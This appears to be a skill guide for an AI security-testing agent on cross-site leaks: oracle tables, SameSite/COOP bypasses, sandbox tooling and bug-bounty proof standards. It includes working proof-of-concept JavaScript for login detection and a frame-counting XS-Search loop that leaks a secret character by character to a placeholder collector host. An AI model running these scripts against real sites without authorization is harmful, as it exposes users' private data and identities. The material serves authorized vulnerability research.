---
name: xs_leaks
description: "Cross-site leaks (XS-Search): frame counting, onload/onerror oracles, cache probing, timing, history.length, CORB/ORB, COOP/COEP, and the defences (SameSite, COOP, Fetch Metadata) that decide exploitability."
---

# Cross-Site Leaks (XS-Leaks / XS-Search)

The Same-Origin Policy stops an attacker page from **reading** a victim-site
response, but not from observing **side effects** of requesting it with the
victim's cookies: did it load, how many frames did it create, how long did it
take, was it cached, where did it redirect. An XS-Leak turns one such side
effect into a 1-bit **oracle** (state A vs state B). Chain enough bits and you
read private data (XS-Search) or learn who the visitor is.

It is real when (a) a state-dependent URL (SD-URL) exists that answers
differently depending on a **secret about the logged-in victim**, (b) the victim's
cookies are actually sent from the attacker origin, and (c) the oracle is
reliable in a current browser. It is noise when the "secret" is public, when
the victim state is only login yes/no on a site where that is already
public, or when the leak works only in a browser configuration nobody uses.

## Attack surface

- **Search / filter / autocomplete endpoints** that reflect the victim's private data count or presence: `/search?q=`, `/inbox?filter=`, `/api/items?owner=me&q=`, admin user lookups. Prefix/substring queries make this a character-by-character reader (XS-Search).
- **Existence/ownership endpoints**: `/users/<name>`, `/projects/<id>`, `/invoice/<id>`, `/files/<id>/download`. 200 for members, 403/404 for others = a membership/ownership oracle.
- **Resources shared privately with specific users** (images, video, audio, PDFs, avatars, attachments). The URL loads only for the intended viewer: de-anonymises the visitor ("leaky resources").
- **Pages whose frame count, redirect target, or cacheability depends on state**: "welcome back" vs login page, onboarding steps, paywalled vs full article, per-role dashboards.
- **Pages with `X-Frame-Options`/`frame-ancestors` that vary by state** (error pages often omit it while real pages set it).
- **Download endpoints** (`Content-Disposition: attachment`) vs inline pages: the browser's behaviour differs per state.
- **postMessage senders** that broadcast to `*` or to any opener/parent (see `postmessage_and_window_attacks`).
- **Cacheable authenticated responses** (missing `Cache-Control: private`, `Vary: Cookie`) leak across navigations.

## Detection

### Step 0: find an SD-URL (this is where the bug is)

Use two sessions (victim-like A, other B) plus an unauthenticated one. For each
candidate GET endpoint, diff everything observable, not just the body:

| Compare between states | Oracle it feeds |
|---|---|
| Status class (2xx vs 4xx/5xx) | `onload`/`onerror` on `<script>`, `<link rel=stylesheet>`, `<img>`, `<audio>`, `<video>`, `<object>` |
| `Content-Type` / `nosniff` / `Content-Disposition` | script/css/img load success, download detection, ORB/CORB |
| Redirect target (`Location`) | redirect detection (`fetch redirect:manual`, CSP, `history.length`, cache) |
| Number of frames in the document | `window.length` frame counting |
| `X-Frame-Options` / `frame-ancestors` / COOP | whether the frame loads, popup `opener` behaviour |
| Response size / time | timing, `Content-Length` via cache/network tricks |
| `Cache-Control`/ETag | cache probing |
| Size-dependent ETag + growing `If-None-Match` | **ETag length leak**: pad the request URL+headers until it crosses Node's 16 KiB limit (431); a size-dependent ETag changes the threshold; observe via `history.length` (2 vs 3) (src: cross-site-etag-length-leak) |
| Set-Cookie / extra requests triggered | connection pool, cache side effects |

If a difference exists only when logged in vs logged out, it is login detection
(low value alone). If it differs between **two logged-in users** (owner vs
non-owner, member vs outsider, has-results vs no-results) it is a real
information leak.

### Oracles: probe → signal

| Oracle | Probe (attacker page) | What distinguishes states |
|---|---|---|
| Event handlers | `<script src=U onload=a() onerror=b()>` (also `<link rel=stylesheet>`, `<img>`, `<audio>`, `<video>`, `<object data=U>`) | success vs error event. For `<script>` and `<link>` the response MUST pass the type/ORB checks; for `<img>` it must be a real image. JSON/HTML 200 on a `<script>` tag still fires `onload` (it parses as a script and throws a separate error) while 4xx fires `onerror` |
| Frame counting | `w=window.open(U); setTimeout(()=>log(w.length),500)` or `iframe.contentWindow.length` | `window.length` = number of child frames. Readable cross-origin. Works when state changes the number of `<iframe>`s on the page |
| Navigation / status | `iframe.onload` count while navigating; `<object>` fallback content (object renders fallback when status is 4xx/5xx) | scriptless variant, works without JS |
| `history.length` | `w=window.open(U); … w.location='about:blank'; history.length` after navigating a same-tab frame/iframe | number of navigations (redirects add entries) — detects extra redirects. In Chrome iframe navigations add to the top `history.length` |
| Cache probing | request `U` with `cache:'force-cache'`/`only-if-cached` (fetch `mode:'no-cors'`), or `fetch(U,{cache:'only-if-cached',mode:'same-origin'})` is blocked cross-origin; use timing on a second load, or `<img>` + `performance.getEntries` | whether a victim resource is cached = the victim visited it. **Chrome and Firefox partition the HTTP cache by top-level site**, so only works for same-site attackers (sibling subdomain) or when attacker page is the one that cached it |
| Timing (network) | `performance.now()` around `fetch(U,{mode:'no-cors',credentials:'include'})` or `<script>` load; Resource Timing `responseEnd-startTime` | state with more work/larger body takes longer. Needs many samples; report the statistics |
| Timing (execution/JS) | `<script src=U>` blocking time; busy-loop contention (Event-loop blocking via a same-process page) | heavy server-side state vs light state |
| Redirect detection | CSP `connect-src` on your page allowing only the first URL: a `securitypolicyviolation` fires if it redirects elsewhere (`blockedURI` stays the original URL). Or the redirect limit: your server redirects 19 times then to `U`; one more redirect makes the `fetch(..,{mode:'no-cors',credentials:'include'})` fail. (`redirect:'manual'` is rejected with `no-cors`.) | is there a redirect (yes/no), not where to |
| Download detection | iframe/`window.open` of `U` then check whether the frame navigated (`onload`/`history.length`, `w.closed`) | `Content-Disposition: attachment` vs inline |
| `X-Frame-Options` / CSP frame-ancestors | `iframe.onload` alone says little: Chromium fires `load` for blocked frames too; compare `contentWindow.length` or history | state-dependent framing headers (test per browser) |
| COOP / `window.opener` | `w=window.open(U); setTimeout(()=>log(w.closed, w.length, w.opener))`; `w.frames[0]` access throws for COOP-isolated | COOP differs per state (e.g. logged-out marketing page vs app) |
| Connection pool | saturate the browser's global socket limit (Chrome: 256 sockets, 6 per host) with hanging requests to attacker hosts, then time a request to a controlled endpoint while victim request is pending | slow vs fast response, no cookie needed; advanced, noisy |
| ID attribute / scroll-to-text | `#:~:text=secret` (text fragment) on a `window.open`/iframe nav, then observe `blur`/`focus`/scroll side effects; or navigating to `#id` and checking whether `onblur` fires on the opener | does an element/id/text exist on the page (note: text fragment needs user activation and top-level navigation) |
| postMessage leaks | listen for `message` on the attacker page after opening/framing `U`; or count messages posted to `window.opener` | state-dependent broadcasts, ready-signals, or `origin: '*'` payloads |
| Error message leaks | `window.onerror` sanitised cross-origin; but `<script>` + `onerror` only gives a generic signal | only if script content is cross-origin-readable (JSONP, CORS-enabled) |
| CORB/ORB side channel | `<img src=U>` of a JSON/HTML response: opaque, blocked body but `onerror` | what the browser blocks tells MIME + status class |

## Exploitation and escalation

### Login / identity detection (cheap, low severity alone)

```html
<script>
const U='https://target.com/api/me.js';   // 200 when logged in, 401 when not
const s=document.createElement('script');
s.src=U; s.onload=()=>report('logged-in'); s.onerror=()=>report('anon');
document.head.appendChild(s);
function report(v){navigator.sendBeacon('https://OAST/'+v)}
</script>
```

### De-anonymisation (leaky resource)

Find a private resource only the target user can load (an image shared to a
specific account, a profile page, `https://<user>.target.com/all`). The attacker
uploads/shares content to **a candidate victim**, then probes it from a hostile
page: `onload` means the visitor IS that user. Scriptless variants use
`<object>`/`<audio>`/`<video>` fallbacks, so it works when JS is blocked.

### XS-Search (read data one bit at a time)

Needs a search endpoint over **the victim's private data**, an oracle that
distinguishes "has results" from "no results", and a way to loop queries.

```html
<script>
// frame-counting XS-Search: /search?q=<prefix> renders N result iframes
const ALPHA='abcdefghijklmnopqrstuvwxyz0123456789_-';
async function has(prefix){
  return new Promise(r=>{
    const w=window.open('https://target.com/search?q='+encodeURIComponent(prefix));
    setTimeout(()=>{const n=w.length; w.close(); r(n>0)},700);
  });
}
(async()=>{
  let known='flag{';
  while(true){
    let hit=false;
    for(const c of ALPHA){ if(await has(known+c)){known+=c;hit=true;break} }
    if(!hit)break;
    navigator.sendBeacon('https://OAST/prog?'+encodeURIComponent(known));
  }
})();
</script>
```

Binary-search the alphabet (`startsWith`-style ranges) when the search supports
operators; use `q=` operators (`from:`, `-term`, `AND`) to ask more per query.
Window-opening needs user activation: bait one click, then loop with `iframe`
(if framing is allowed) or reuse the opened window (`w.location=...`).

Error-event variant (when state flips a status code):

```js
function probe(u){return new Promise(r=>{
 const s=document.createElement('script'); s.src=u;
 s.onload=()=>r(1); s.onerror=()=>r(0); document.body.append(s)})}
```

## Bypasses

- **`SameSite=Lax` default**: use top-level navigations (`window.open`, form GET, `<a>`) rather than subresource loads. Lax cookies are sent on these. `Lax+POST`: cookies without an explicit `SameSite` attribute are sent on top-level cross-site **POST** within 2 minutes of being set (Chrome "Lax+POST" grace period).
- **`X-Frame-Options`/`frame-ancestors` block iframes**: use `window.open` (counts via `w.length`, `w.closed`, history). COOP-isolated popups lose the reference, so use frames when COOP is on.
- **No script allowed (CSP on the attacker page does not matter, but a sandboxed context may)**: scriptless `<object>`/`<img>`/`<link>` fallbacks or `loading=lazy` + `fetchpriority` timing.
- **Cache partitioning** blocks cross-site cache probes: move to a same-site attacker origin (subdomain XSS/takeover — see `subdomain_takeover`), or switch oracle.
- **Cross-site cookies on subresources**: `SameSite=None` cookies are sent from a foreign page by default only in Chromium (Firefox partitions, Safari blocks). Frame and subresource oracles are Chromium results; popup oracles travel further.
- **A Fetch Metadata Resource Isolation policy** rejects the request at the server; check whether the server only applies it to `fetch` and not to navigations (`Sec-Fetch-Mode: navigate` + `Sec-Fetch-Dest: document` is usually allowed, and that is all `window.open` needs).
- **Opaque responses**: cross-origin `fetch(no-cors)` hides status. Use element-type-specific tags that expose status as events, or Resource Timing (`transferSize`, `encodedBodySize` are `0` without `Timing-Allow-Origin`; only the entry's existence and start/end timestamps remain, which is still a timing oracle).
- **`Cross-Origin-Resource-Policy: same-origin`/`same-site`**: blocks `<img>`/`<script>` loads, but the failure itself is the oracle if CORP is only set on one of the two states.
- **Rate limits on the victim endpoint**: the **victim's browser** makes the requests from its own IP/session; server-side per-IP limits rarely stop it, per-user limits do.
- **Randomised/obfuscated URLs**: use `<form>` GET or `window.open` with the dynamic token learned via a first leak.

## Tooling in the sandbox

- **Attacker origin**: `mkdir -p /workspace/pocs && python3 -m http.server 8088 -d /workspace/pocs`; open `http://127.0.0.1:8088/leak.html` in `browser_exec` while it holds a logged-in victim session for the target. 127.0.0.1 is cross-site to the target, which is what you need. Use **two** browser sessions (`session="victim"`, `session="other"`) for victim vs other user; clear cookies between trials.
- **Collect results**: `navigator.sendBeacon` to an interactsh URL and read `interactsh-client` logs, or `fetch('http://127.0.0.1:8088/log?...')` into a tiny Python handler. Log raw timings (not just yes/no) so triage can verify the separation.
- **Probe SD-URLs with curl first**: `curl -s -o /dev/null -w '%{http_code} %{size_download} %{time_total}\n' -b 'session=A' URL` for each of the three states, repeat 20x and compare.
- **Frame/timing oracles**: run the oracle JS with `js(...)` in `browser_exec`, run trials in a loop, print the table. Collect results into a `window.__results` array and read it back.
- **Browser flags** for experiments: confirm in default Chromium first; then test the alternative in Firefox if installed. Do not weaken protections (no `--disable-web-security`) and then claim impact; the PoC must work in default settings.
- If the target must reach your content (CSS/XS-Leak with attacker-controlled injected markup), use `cloudflared tunnel --url http://localhost:8088` to get an https URL.

## Proof standard

- A PoC page, hosted on an origin that is **cross-site** to the target, which in a default browser, with a second (victim) account logged in, outputs the secret or identity. Show the three-state table (victim / other user / anon) with raw results.
- For timing and other statistical oracles: sample count, mean, stdev, and accuracy percentage (e.g. 97 of 100 trials correct) in both browsers you tested.
- State the cookie `SameSite` value and why the cookie is sent in your PoC (top-level `window.open` for Lax).
- Name the **secret learned** (membership of a private project, existence of an email, first characters of a message). "Detects login state" with no private datum is low/informative.

## Triage reality

- Programs rate XS-Leaks low to medium. They pay when a **specific, private** attribute of another user is revealed, and often close login-detection and "does this public thing exist" as informative or "by design".
- Many programs list "XS-Leaks" or "login detection" as out of scope; read the policy first.
- Response size/timing leaks on rate-limited, public endpoints are usually closed. Frame counting, status-code oracles on membership, and search XS-Search against private data are the accepted ones.
- A fix that makes both states identical (same status, same frame count, no `X-Frame-Options` difference) is what programs implement; mention it.

## Reference files

Longer material moved out of this file word for word. Load one when you need it, e.g. `references/detection.md`:

- `references/detection.md` — the rest of "Detection": False-positive checks (do all).
- `references/exploitation_and_escalation.md` — the rest of "Exploitation and escalation": Timing amplification; Cache probing; Chains to higher impact.
- `references/defences.md` — the full section "Defences and how to tell whether a leak is exploitable or blocked".
- `references/disclosed_report_tells.md` — disclosed-report case write-ups: the full "Tells from disclosed reports" section.
